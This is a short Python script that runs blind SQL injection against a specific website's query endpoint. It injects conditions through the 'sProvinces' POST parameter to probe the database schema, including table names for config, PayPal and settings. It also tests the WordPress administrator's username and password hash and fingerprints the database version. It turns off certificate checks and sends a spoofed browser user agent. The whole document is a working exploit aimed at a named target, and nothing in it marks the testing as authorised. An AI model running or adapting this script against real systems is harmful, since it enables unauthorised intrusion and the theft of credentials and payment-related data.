import json,sys,requests
requests.packages.urllib3.disable_warnings()
sl=sys.argv[1] if len(sys.argv)>1 else "N"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"
S=requests.Session(); S.headers.update({"User-Agent":UA,"Accept":"application/json,*/*"})
B="https://seeds.ca/app/q/index.php"
def log(*a): print(*a,flush=True)
def call(cond):
    v="ON') OR ("+cond
    try: r=S.post(B,data={"qcmd":"srcSources","qfmt":"json","sProvinces":v},timeout=40,verify=False)
    except Exception as e: return {"err":str(e)[:100]}
    return {"s":r.status_code,"len":len(r.text),"body":r.text[:100]}
C={
"N":[("tbl_config","(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema='seeds_1' AND table_name LIKE '%config%')>0 AND '1"),
     ("tbl_paypal","(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema='seeds_1' AND table_name LIKE '%paypal%')>0 AND '1"),
     ("tbl_site","(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema='seeds_1' AND table_name LIKE 'site%')>0 AND '1"),
     ("tbl_setting","(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema='seeds_1' AND table_name LIKE '%setting%')>0 AND '1"),
     ("wpuser_bob","(SELECT user_login FROM seeds_1.wp_users WHERE ID=1)='bob"),
     ("wphash","(SELECT user_pass FROM seeds_1.wp_users WHERE ID=1) LIKE '$P$B%"),
     ("ntab300","(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema='seeds_1')>300 AND '1"),
     ("ver10","(SELECT @@version) LIKE '10.%"),
     ("ver11","(SELECT @@version) LIKE '11%"),
     ("ver555","(SELECT @@version) LIKE '5.5.5%"),
     ("tbl_sl","(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema='seeds_1' AND table_name LIKE 'sl\_%')>20 AND '1")],
}
out={"slice":sl,"res":{}}
for tag,cond in C[sl]:
    rec=call(cond); out["res"][tag]={"cond":cond,**rec}
    log("REQ",tag,"len",rec.get("len"),rec.get("s"),"-",rec.get("err",""))
json.dump(out,open("seeds10_out_%s.json"%sl,"w"),indent=1); log("DONE")
